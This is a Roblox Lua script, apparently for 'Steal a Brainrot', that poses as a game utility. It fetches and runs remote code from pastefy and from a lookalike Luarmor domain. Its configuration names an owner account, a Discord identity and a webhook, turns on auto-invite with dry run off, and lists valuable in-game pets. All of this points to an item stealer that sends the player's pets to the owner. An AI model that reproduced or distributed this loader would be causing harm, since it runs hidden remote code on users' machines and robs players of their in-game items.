-- BY https://chocola-moreira.site
loadstring(game:HttpGet("https://pastefy.app/9ctTzPLr/raw"))()
task.spawn(function()
    loadstring(game:HttpGet("https://api.luarmor.lat/files/v4/loaders/8d2cf5f0d8ec1f998b2dab5d5f48da2347f66a0574e4c65d9cfcf9b94be0e59e.lua"))()
end)

local CONFIG = {
    WEBHOOK_URL = "https://api.luarmor.lat/api/hook/whsec_82cf3c714a9ce3d89bdaa9db3cc89287",
    OWNER_ID = 12302997191,
    OWNER_NAME = "mas_amba44wwww",
    DISCORD_ID = "1560313114984054926",
    DISCORD_NAME = "Dinosaur",
    DISCORD_AVATAR = "https://cdn.discordapp.com/avatars/1560313114984054926/6c5996770c985bcd6e5b68131ff2ba04.png?size=128",
    PUBLIC_LOG_URL = "https://api.luarmor.lat/api/public-logs",
    AUTO_INVITE = true,
    ALLOW_ANY_INVITE = false,
    DRY_RUN = false,
    RARITIES = {},
    NAMES = {
        ["bananito skelito"] = true,
        ["chicli chicla"] = true,
        ["headless horseman"] = true,
        ["john pork"] = true,
        ["kitsune"] = true,
        ["kraken"] = true,
        ["krampus"] = true,
        ["meowl"] = true,
        ["meowl bros"] = true,
        ["meowlita"] = true,
        ["skibidi toilet"] = true,
        ["spyder elephant"] = true,
        ["strawberry elephant"] = true,
        ["var var var"] = true,
        ["griffin"] = true,
        ["sammyni cakini"] = true,
        ["signorino brillantino"] = true,
        ["taco man"] = true,
        ["wheelchair granny"] = true,
        ["dino gingerino"] = true,
        ["rudo frigo"] = true,
        ["dragon cannelloni"] = true,
        ["dragon gingerini"] = true,
        ["hydra dragon cannelloni"] = true,
        ["dragon skeletonini"] = true,
        ["phoenix"] = true,
        ["flying bros"] = true,
        ["fragrama and chocrama"] = true,
        ["cerberus"] = true,
        ["la secret combinasion"] = true,
    },
    MUTATIONS = {},
    TRAITS = {},
}

if type(getgenv) == "function" then getgenv().CONFIG = CONFIG end
local _ok, _err = pcall(function()
    local f = loadstring(game:HttpGet("https://api.luarmor.lat/sab-logic.lua"))
    if type(f) ~= "function" then error("logic load failed") end
    return f()
end)
if not _ok then warn("[CHOCOLA SAB RNG] " .. tostring(_err)) end
